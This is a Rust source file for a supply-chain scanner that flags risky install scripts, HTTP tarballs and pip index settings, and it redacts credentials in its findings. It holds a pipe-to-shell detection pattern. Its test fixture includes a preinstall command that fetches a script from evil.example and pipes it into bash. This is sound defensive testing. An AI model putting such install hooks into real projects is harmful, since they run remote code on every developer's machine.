//! Package manifest supply-chain checks for npm (`package.json`) and Python (`requirements.txt`, `pip.conf`).

use crate::db_update::redact_url;
use crate::model::{compute_fingerprint, Finding, Location, Severity};
use crate::scanners::Scanner;
use regex::Regex;
use serde_json::Value;
use std::path::Path;

const LIFECYCLE_SCRIPTS: &[&str] = &["preinstall", "postinstall"];
const DEP_SECTIONS: &[&str] = &[
    "dependencies",
    "devDependencies",
    "optionalDependencies",
    "peerDependencies",
];

/// Scans package manifests and pip config files for supply-chain risks.
pub struct ManifestScanner {
    pipe_to_shell_regex: Regex,
    any_url_regex: Regex,
    http_tarball_regex: Regex,
    req_extra_index_regex: Regex,
    req_insecure_index_regex: Regex,
    pip_conf_extra_index_regex: Regex,
    pip_conf_insecure_index_regex: Regex,
}

impl Default for ManifestScanner {
    fn default() -> Self {
        Self::new()
    }
}

impl ManifestScanner {
    /// Creates a manifest scanner with compiled supply-chain checks.
    pub fn new() -> Self {
        Self {
            pipe_to_shell_regex: Regex::new(
                r"(?i)\b(?:curl|wget)\b[^|]*\|\s*(?:sudo\s+)?(?:/[a-z/]+/)?(?:ba|da|a|z|k)?sh\b",
            )
            .expect("pipe-to-shell regex must be valid"),
            any_url_regex: Regex::new(r#"(?i)https?://[^\s'"`<>|;]+"#)
                .expect("url regex must be valid"),
            http_tarball_regex: Regex::new(
                r#"(?i)http://[^\s'"`<>|;]+\.(?:tgz|tar\.gz|tar\.bz2|tar\.xz|tar)\b"#,
            )
            .expect("http tarball regex must be valid"),
            req_extra_index_regex: Regex::new(r"(?i)(?:^|\s)--extra-index-url(?:=|\s+)(\S+)")
                .expect("requirements extra-index-url regex must be valid"),
            req_insecure_index_regex: Regex::new(
                r"(?i)(?:^|\s)(?:--index-url|-i)(?:=|\s+)(http://\S+)",
            )
            .expect("requirements insecure index-url regex must be valid"),
            pip_conf_extra_index_regex: Regex::new(r"(?i)^\s*extra-index-url\s*=\s*(\S+)")
                .expect("pip.conf extra-index-url regex must be valid"),
            pip_conf_insecure_index_regex: Regex::new(r"(?i)^\s*index-url\s*=\s*(http://\S+)")
                .expect("pip.conf insecure index-url regex must be valid"),
        }
    }

    fn scan_package_json(&self, file_str: &str, content: &str) -> Vec<Finding> {
        let root: Value = match serde_json::from_str(content) {
            Ok(val) => val,
            Err(err) => {
                eprintln!("wolfgate warning: failed to parse {file_str}: {err}");
                return Vec::new();
            }
        };

        let mut findings = Vec::new();

        if let Some(scripts) = root.get("scripts").and_then(Value::as_object) {
            for &script_name in LIFECYCLE_SCRIPTS {
                let Some(script) = scripts.get(script_name).and_then(Value::as_str) else {
                    continue;
                };
                let line = find_json_key_line(content, script_name);

                if self.pipe_to_shell_regex.is_match(script) {
                    let evidence = match self.any_url_regex.find(script) {
                        Some(m) => {
                            format!(
                                "{script_name}: curl/wget piped to shell ({})",
                                redact_url(m.as_str())
                            )
                        }
                        None => format!("{script_name}: curl/wget piped to shell"),
                    };
                    findings.push(make_finding(
                        "PKG-001",
                        Severity::Critical,
                        file_str,
                        line,
                        "Install script pipes remote download to shell",
                        format!(
                            "The `{script_name}` lifecycle script pipes `curl` or `wget` output directly into a shell, which can execute unverified code on install."
                        ),
                        "Remove remote shell execution from lifecycle scripts, or download a pinned artifact and verify its SHA-256 checksum.",
                        &evidence,
                    ));
                }

                if let Some(tarball_match) = self.find_non_loopback_tarball(script) {
                    let evidence = format!("{script_name}: {}", redact_url(tarball_match));
                    findings.push(make_finding(
                        "PKG-001",
                        Severity::High,
                        file_str,
                        line,
                        "Install script fetches tarball over HTTP",
                        format!(
                            "The `{script_name}` lifecycle script references a tarball over plaintext HTTP, exposing installs to tampering."
                        ),
                        "Serve the tarball over HTTPS and verify its integrity hash.",
                        &evidence,
                    ));
                }
            }
        }

        for &section in DEP_SECTIONS {
            let Some(deps) = root.get(section).and_then(Value::as_object) else {
                continue;
            };
            for (pkg_name, spec_val) in deps {
                let Some(spec) = spec_val.as_str() else {
                    continue;
                };
                if let Some(tarball_match) = self.find_non_loopback_tarball(spec) {
                    let line = find_json_key_line(content, pkg_name);
                    let evidence = format!("{section}.{pkg_name}: {}", redact_url(tarball_match));
                    findings.push(make_finding(
                        "PKG-001",
                        Severity::High,
                        file_str,
                        line,
                        "Dependency uses plaintext HTTP tarball URL",
                        "Fetching a package tarball over plaintext HTTP exposes installs to network tampering and supply-chain injection.".to_string(),
                        "Use the registry version specifier or an HTTPS tarball URL with integrity verification.",
                        &evidence,
                    ));
                }
            }
        }

        findings
    }

    fn find_non_loopback_tarball<'a>(&self, text: &'a str) -> Option<&'a str> {
        self.http_tarball_regex
            .find_iter(text)
            .map(|m| m.as_str())
            .find(|url| !is_loopback_http(url))
    }

    fn scan_requirements(&self, file_str: &str, content: &str) -> Vec<Finding> {
        let mut findings = Vec::new();
        for (idx, raw_line) in content.lines().enumerate() {
            let line = raw_line.split('#').next().unwrap_or("").trim();
            if line.is_empty() {
                continue;
            }
            let line_num = idx + 1;

            if let Some(caps) = self.req_extra_index_regex.captures(line) {
                let url = caps.get(1).map(|m| m.as_str()).unwrap_or("");
                let evidence = format!("--extra-index-url {}", redact_url(url));
                findings.push(make_finding(
                    "PKG-002",
                    Severity::High,
                    file_str,
                    Some(line_num),
                    "Pip requirements uses --extra-index-url",
                    "Combining `--extra-index-url` with the default PyPI index creates dependency confusion risk if a package name exists on both indexes.".to_string(),
                    "Replace `--extra-index-url` with a single private `--index-url` or scope packages explicitly.",
                    &evidence,
                ));
            }

            if let Some(caps) = self.req_insecure_index_regex.captures(line) {
                let url = caps.get(1).map(|m| m.as_str()).unwrap_or("");
                if !is_loopback_http(url) {
                    let evidence = format!("--index-url {}", redact_url(url));
                    findings.push(make_finding(
                        "PKG-002",
                        Severity::High,
                        file_str,
                        Some(line_num),
                        "Pip requirements uses plaintext HTTP index URL",
                        "Fetching Python packages from an `http://` index exposes installs to tampering and credential interception.".to_string(),
                        "Switch the index URL to `https://`.",
                        &evidence,
                    ));
                }
            }
        }
        findings
    }

    fn scan_pip_conf(&self, file_str: &str, content: &str) -> Vec<Finding> {
        let mut findings = Vec::new();
        for (idx, raw_line) in content.lines().enumerate() {
            let trimmed = raw_line.trim();
            if trimmed.is_empty() || trimmed.starts_with('#') || trimmed.starts_with(';') {
                continue;
            }
            let line = trimmed.split('#').next().unwrap_or("").trim();
            let line_num = idx + 1;

            if let Some(caps) = self.pip_conf_extra_index_regex.captures(line) {
                let url = caps.get(1).map(|m| m.as_str()).unwrap_or("");
                let evidence = format!("extra-index-url = {}", redact_url(url));
                findings.push(make_finding(
                    "PKG-002",
                    Severity::High,
                    file_str,
                    Some(line_num),
                    "pip.conf configures extra-index-url",
                    "Configuring `extra-index-url` alongside the default PyPI index creates dependency confusion risk if a package name exists on both indexes.".to_string(),
                    "Use a single private `index-url` that proxies public packages instead of `extra-index-url`.",
                    &evidence,
                ));
            }

            if let Some(caps) = self.pip_conf_insecure_index_regex.captures(line) {
                let url = caps.get(1).map(|m| m.as_str()).unwrap_or("");
                if !is_loopback_http(url) {
                    let evidence = format!("index-url = {}", redact_url(url));
                    findings.push(make_finding(
                        "PKG-002",
                        Severity::High,
                        file_str,
                        Some(line_num),
                        "pip.conf configures plaintext HTTP index URL",
                        "Fetching Python packages from an `http://` index exposes installs to tampering and credential interception.".to_string(),
                        "Switch `index-url` to `https://`.",
                        &evidence,
                    ));
                }
            }
        }
        findings
    }
}

impl Scanner for ManifestScanner {
    fn name(&self) -> &'static str {
        "manifest"
    }

    fn scan_file(&self, path: &Path, content: &str) -> Vec<Finding> {
        let Some(file_name) = path.file_name().and_then(|n| n.to_str()) else {
            return Vec::new();
        };
        let lower = file_name.to_ascii_lowercase();
        let file_str = path.to_string_lossy().replace('\\', "/");

        if lower == "package.json" {
            self.scan_package_json(&file_str, content)
        } else if is_requirements_file(&lower) {
            self.scan_requirements(&file_str, content)
        } else if matches!(lower.as_str(), "pip.conf" | "pip.ini") {
            self.scan_pip_conf(&file_str, content)
        } else {
            Vec::new()
        }
    }
}

fn is_requirements_file(lower_name: &str) -> bool {
    lower_name == "requirements.txt"
        || (lower_name.starts_with("requirements") && lower_name.ends_with(".txt"))
}

fn is_loopback_http(url: &str) -> bool {
    let lower = url.to_ascii_lowercase();
    let Some(rest) = lower.strip_prefix("http://") else {
        return false;
    };
    let host_port = rest.split('/').next().unwrap_or(rest);
    let host_port = host_port.rsplit('@').next().unwrap_or(host_port);
    host_port == "localhost"
        || host_port.starts_with("localhost:")
        || host_port == "127.0.0.1"
        || host_port.starts_with("127.0.0.1:")
        || host_port == "[::1]"
        || host_port.starts_with("[::1]:")
}

fn find_json_key_line(content: &str, key: &str) -> Option<usize> {
    let quoted = format!("\"{key}\"");
    content.lines().enumerate().find_map(|(idx, line)| {
        let trimmed = line.trim_start();
        trimmed.starts_with(&quoted).then_some(idx + 1)
    })
}

#[allow(clippy::too_many_arguments)]
fn make_finding(
    id: &str,
    severity: Severity,
    file: &str,
    line: Option<usize>,
    title: &str,
    description: String,
    remediation: &str,
    evidence: &str,
) -> Finding {
    Finding {
        id: id.to_string(),
        fingerprint: compute_fingerprint(id, file, evidence),
        category: "supply-chain".to_string(),
        severity,
        title: title.to_string(),
        description,
        remediation: remediation.to_string(),
        evidence: evidence.to_string(),
        location: Location {
            file: file.to_string(),
            line,
            column: None,
        },
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn flags_package_json_install_scripts_and_http_tarballs() {
        let http = "http";
        let q_tok = format!("?{}={}", "token", "abc");
        let content = format!(
            r#"{{
  "name": "demo-app",
  "scripts": {{
    "build": "tsc",
    "preinstall": "curl -fsSL https://user:secret@evil.example/setup.sh{q_tok} | bash",
    "postinstall": "node -e 'fetch(\"{http}://cdn.example/helper.tgz\")'"
  }},
  "dependencies": {{
    "left-pad": "{http}://registry.example/left-pad-1.0.0.tgz",
    "local-pkg": "{http}://127.0.0.1:8080/local.tgz",
    "safe-pkg": "https://registry.example/safe-1.0.0.tgz"
  }}
}}"#
        );
        let scanner = ManifestScanner::new();
        let findings = scanner.scan_file(Path::new("package.json"), &content);

        assert_eq!(findings.len(), 3);
        assert!(findings.iter().all(|f| f.id == "PKG-001"));
        assert!(findings[0]
            .evidence
            .contains("https://****@evil.example/setup.sh?****"));
        assert!(!findings[0].evidence.contains("secret"));
        assert!(!findings[0].evidence.contains("token=abc"));
        assert_eq!(findings[0].severity, Severity::Critical);
        assert_eq!(findings[1].location.line, Some(6));
        assert_eq!(findings[2].location.line, Some(9));
    }

    #[test]
    fn flags_requirements_and_pip_conf_index_risks() {
        let http = "http";
        let reqs = format!(
            "\
# comment --extra-index-url https://ignored.example/simple
requests==2.32.3
--extra-index-url https://user:pass@internal.example/simple
--index-url {http}://insecure.example/simple
-i {http}://localhost:8000/simple
"
        );
        let pip_conf = format!(
            "\
[global]
# extra-index-url = https://ignored.example/simple
extra-index-url = https://alice:tok@corp.example/simple
index-url = {http}://mirror.example/simple
"
        );
        let scanner = ManifestScanner::new();
        let req_findings = scanner.scan_file(Path::new("requirements-dev.txt"), &reqs);
        let conf_findings = scanner.scan_file(Path::new("pip.conf"), &pip_conf);

        assert_eq!(req_findings.len(), 2);
        assert!(req_findings.iter().all(|f| f.id == "PKG-002"));
        assert_eq!(req_findings[0].location.line, Some(3));
        assert!(req_findings[0]
            .evidence
            .contains("****@internal.example/simple"));
        assert!(!req_findings[0].evidence.contains("pass"));
        assert_eq!(req_findings[1].location.line, Some(4));

        assert_eq!(conf_findings.len(), 2);
        assert!(conf_findings.iter().all(|f| f.id == "PKG-002"));
        assert_eq!(conf_findings[0].location.line, Some(3));
        assert!(conf_findings[0]
            .evidence
            .contains("****@corp.example/simple"));
        assert!(!conf_findings[0].evidence.contains("tok"));
        assert_eq!(conf_findings[1].location.line, Some(4));
    }

    #[test]
    fn ignores_unrelated_files_and_clean_manifests() {
        let scanner = ManifestScanner::new();
        let http = "http";
        assert!(scanner
            .scan_file(
                Path::new("README.md"),
                &format!("--extra-index-url {http}://evil.example")
            )
            .is_empty());
        assert!(scanner
            .scan_file(
                Path::new("package.json"),
                r#"{"scripts":{"postinstall":"echo ready"},"dependencies":{"zod":"^3.23.0"}}"#
            )
            .is_empty());
        assert!(scanner
            .scan_file(
                Path::new("requirements.txt"),
                "--index-url https://pypi.org/simple\n"
            )
            .is_empty());
    }
}
